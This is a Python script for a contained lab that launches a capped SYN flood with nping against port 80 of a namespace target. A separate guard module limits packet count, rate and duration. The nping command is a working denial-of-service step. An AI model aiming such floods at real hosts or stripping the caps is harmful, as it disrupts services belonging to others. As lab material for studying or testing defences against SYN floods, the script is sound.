#!/usr/bin/env python3
"""Lab attack: bounded SYN burst with nping (NEEDS ROOT: raw sockets) at the lab target port 80.
Caps: <= 20,000 packets, <= 2,000 pps, <= 120 s. Run inside the namespace."""
import shutil
import subprocess

import guard


def main():
    ap = guard.base_parser(__doc__)
    ap.add_argument("--count", type=int, default=5000)
    ap.add_argument("--rate", type=int, default=1000)
    a = ap.parse_args()
    n = guard.check_count(a.count, guard.MAX_PACKETS, "count")
    rate = guard.check_rate(a.rate)
    guard.check_duration(-(-n // rate))  # seconds the burst would last
    _, dst = guard.endpoints(a.mode, "attacker")
    cmd = ["nping", "--tcp", "--flags", "syn", "-p", "80", "-c", str(n), "--rate", str(rate), "--hide-sent", dst]
    def run():
        if not shutil.which("nping"):
            raise guard.GuardError("nping not installed (sudo pacman -S nmap)")
        subprocess.run(cmd, check=False, stdout=subprocess.DEVNULL)
    return guard.finish(a, ["exec: " + " ".join(cmd)], run)


if __name__ == "__main__":
    raise SystemExit(guard.main_guard(main))
